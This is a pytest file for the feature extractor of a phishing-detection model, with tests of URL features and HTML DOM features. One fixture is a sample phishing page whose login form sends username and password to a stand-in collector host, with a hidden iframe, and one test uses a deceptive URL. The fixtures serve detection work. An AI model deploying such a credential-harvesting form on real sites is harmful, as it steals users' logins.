"""Tests for the feature extraction pipeline.

Run from the ml-service directory:

    pip install -r dev_req.txt
    python -m pytest
"""

import os
import sys

# Make src/ importable without installing the package.
sys.path.insert(0, os.path.join(os.path.dirname(__file__), "..", "src"))

from preprocess import (  # noqa: E402
    calculate_entropy,
    extract_dom_features,
    extract_url_features,
)


def test_calculate_entropy_empty():
    assert calculate_entropy("") == 0


def test_calculate_entropy_uniform_is_positive():
    assert calculate_entropy("abcd") > 0
    # A single repeated character has zero entropy.
    assert calculate_entropy("aaaa") == 0


def test_url_features_benign():
    f = extract_url_features("https://example.com/")
    assert f["has_ip"] == 0
    assert f["has_at_symbol"] == 0
    assert f["has_sensitive_words"] == 0
    assert f["num_subdomains"] == 0
    assert f["url_length"] == len("https://example.com/")


def test_url_features_suspicious():
    url = "http://192.168.0.1@login-secure.account.verify.example.com/?a=1&b=2"
    f = extract_url_features(url)
    assert f["has_ip"] == 1
    assert f["has_at_symbol"] == 1
    assert f["has_sensitive_words"] == 1  # login / secure / account / verify
    assert f["num_parameters"] == 2
    assert f["num_subdomains"] >= 1
    assert f["num_hyphens"] == url.count("-")


def test_url_features_all_16_keys_present_when_combined():
    url_feats = extract_url_features("https://example.com/login")
    expected = {
        "url_length", "has_ip", "has_at_symbol", "num_hyphens", "num_subdomains",
        "url_entropy", "num_digits", "num_parameters", "has_sensitive_words",
    }
    assert expected.issubset(url_feats.keys())


def _write_html(tmp_path, html):
    p = tmp_path / "page.html"
    p.write_text(html, encoding="utf-8")
    return str(p)


def test_dom_features_benign(tmp_path):
    html = """
    <html><body>
      <p>Hello world, this is a normal page with plenty of visible text.</p>
      <a href="https://example.com/about">About</a>
    </body></html>
    """
    path = _write_html(tmp_path, html)
    f = extract_dom_features(path, "https://example.com/")
    assert f["has_password_field"] == 0
    assert f["has_hidden_iframe"] == 0
    assert f["suspicious_form_action"] == 0
    assert f["num_input_fields"] == 0


def test_dom_features_phishing(tmp_path):
    html = """
    <html><body>
      <form action="https://evil-collector.com/steal">
        <input type="text" name="user">
        <input type="password" name="pass">
      </form>
      <iframe style="display:none" src="https://tracker.example/x"></iframe>
      <a href="#">Click</a>
      <a href="javascript:void(0)">More</a>
      <a href="https://external-site.com/a">Out</a>
    </body></html>
    """
    path = _write_html(tmp_path, html)
    f = extract_dom_features(path, "https://mybank.example/")
    assert f["has_password_field"] == 1
    assert f["has_hidden_iframe"] == 1
    assert f["suspicious_form_action"] == 1
    assert f["num_input_fields"] == 2
    assert f["empty_links_ratio"] > 0
    assert f["external_link_ratio"] > 0


def test_dom_features_missing_file_returns_defaults():
    # Non-existent path should not raise; returns the zeroed default dict.
    f = extract_dom_features("/no/such/file.html", "https://example.com/")
    assert f["num_input_fields"] == 0
    assert f["has_password_field"] == 0
